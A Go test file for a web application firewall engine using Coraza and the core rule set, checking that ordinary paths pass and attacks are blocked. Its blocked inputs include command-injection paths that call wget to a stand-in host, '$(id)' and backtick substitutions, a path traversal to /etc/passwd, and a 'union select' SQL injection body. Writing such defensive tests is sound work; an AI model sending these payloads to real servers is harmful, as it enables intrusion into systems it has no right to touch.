package wafengine

import (
	"context"
	"io/fs"
	"net/http"
	"net/url"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"

	coreruleset "github.com/corazawaf/coraza-coreruleset/crs/v4"
	"github.com/corazawaf/coraza/v3"
	"github.com/evumi/berth/internal/core"
	"github.com/evumi/berth/internal/wafwire"
)

// What an update of Coraza or of the core rule set may break without a word.

// crsText is every rule file, each rule on a line of its own.
func crsText(t *testing.T) string {
	t.Helper()
	var b strings.Builder
	err := fs.WalkDir(coreruleset.FS, ".", func(p string, d fs.DirEntry, err error) error {
		if err != nil || !strings.HasSuffix(p, ".conf") {
			return err
		}
		x, err := fs.ReadFile(coreruleset.FS, p)
		b.Write(x)
		return err
	})
	if err != nil || b.Len() < 100_000 {
		t.Fatal(err, b.Len())
	}
	return strings.ReplaceAll(b.String(), "\\\n", "")
}

// third_party/coraza does not fill the RULE collection.
func TestNoRuleReadsRULE(t *testing.T) {
	used := regexp.MustCompile(`(?im)%\{rule\.|^\s*SecRule[^"]*\bRULE(?::|\||\s)`)
	for _, text := range []string{crsText(t), coraza.RecommendedConfig, ssrfDirectives(core.WAFSSRFLog)} {
		if m := used.FindString(text); m != "" {
			t.Errorf("a rule reads RULE: %q", m)
		}
	}
}

func TestPathCommandRules(t *testing.T) {
	var got []int
	for _, m := range regexp.MustCompile(`(?m)^SecRule \S*REQUEST_FILENAME\S* .*?id:(932\d+)`).FindAllStringSubmatch(crsText(t), -1) {
		id, _ := strconv.Atoi(m[1])
		got = append(got, id)
	}
	slices.Sort(got)
	if want := slices.Sorted(slices.Values(pathCommandRules)); !slices.Equal(got, want) {
		t.Errorf("rules that look for commands in the path: %v, pathCommandRules has %v", got, want)
	}
}

func TestPaths(t *testing.T) {
	e, p := New("test", 2), testProfile()
	if failed, err := e.Configure(context.Background(), []core.WAFProfile{p}); err != nil || len(failed) > 0 {
		t.Fatal(failed, err)
	}
	get := func(path string) wafwire.Verdict {
		return inspect(t, e, wafwire.Request{ProfileID: p.ID, Method: "GET", URI: (&url.URL{Path: path}).EscapedPath(), Protocol: "HTTP/1.1", Host: "shop.example",
			Headers: http.Header{"User-Agent": {"Mozilla/5.0 Chrome/131"}, "Accept": {"*/*"}}})
	}
	for _, path := range []string{
		"/_next/static/chunks/app/[locale]/page-5f1c2d3e.js", "/_next/static/chunks/app/[locale]/(shop)/products/[...slug]/page-1a.js", "/_next/static/chunks/app/[[...slug]]/layout-1a.js",
		"/_next/static/chunks/app/@modal/(.)photo/[id]/page-1.js", "/_next/data/build/en/posts/[id].json", "/assets/[slug].abc.js",
		"/api/whoami", "/blog/how-to-use-curl-and-wget-in-bash", "/docs/bash/for-loops", "/wiki/Tail_(disambiguation)", "/kill/bill", "/env", "/中文/报告 (1).pdf", "/files/Q&A 2026.pdf", "/odata/Products('abc')",
	} {
		if v := get(path); v.Action != "allow" {
			t.Errorf("%s: %s %v", path, v.Action, v.Matches)
		}
	}
	for _, path := range []string{"/x;wget http://203.0.113.9/a.sh", "/x|wget http://e.example/", "/$(id)", "/`whoami`", "/a${IFS}b", "/../../etc/passwd"} {
		if v := get(path); v.Action != "block" {
			t.Errorf("%s: %s", path, v.Action)
		}
	}
}

// Exclusions of one parameter move the others: with upstream's 3.8 cache a rule was then shown
// another value and the attack in q passed, although no exclusion names q.
func TestExclusionsDoNotHideOtherParameters(t *testing.T) {
	p := testProfile()
	p.Exclusions = []core.WAFExclusion{{RuleID: 942140, PathPrefix: "/", Target: "ARGS:json.a"}, {RuleID: 942190, PathPrefix: "/", Target: "ARGS:json.zzz"}}
	e := New("test", 2)
	if failed, err := e.Configure(context.Background(), []core.WAFProfile{p}); err != nil || len(failed) > 0 {
		t.Fatal(failed, err)
	}
	for _, body := range []string{`{"a":"x","q":"union select","q":"blue"}`, `{"a":"x","q":"blue","q":"union select"}`} {
		v := inspect(t, e, wafwire.Request{ProfileID: p.ID, Method: "POST", URI: "/api", Protocol: "HTTP/1.1", Host: "shop.example", Body: []byte(body),
			Headers: http.Header{"User-Agent": {"Mozilla/5.0"}, "Accept": {"*/*"}, "Content-Type": {"application/json"}, "Content-Length": {strconv.Itoa(len(body))}}})
		if v.Action != "block" {
			t.Errorf("%s: %s %v", body, v.Action, v.Matches)
		}
	}
}
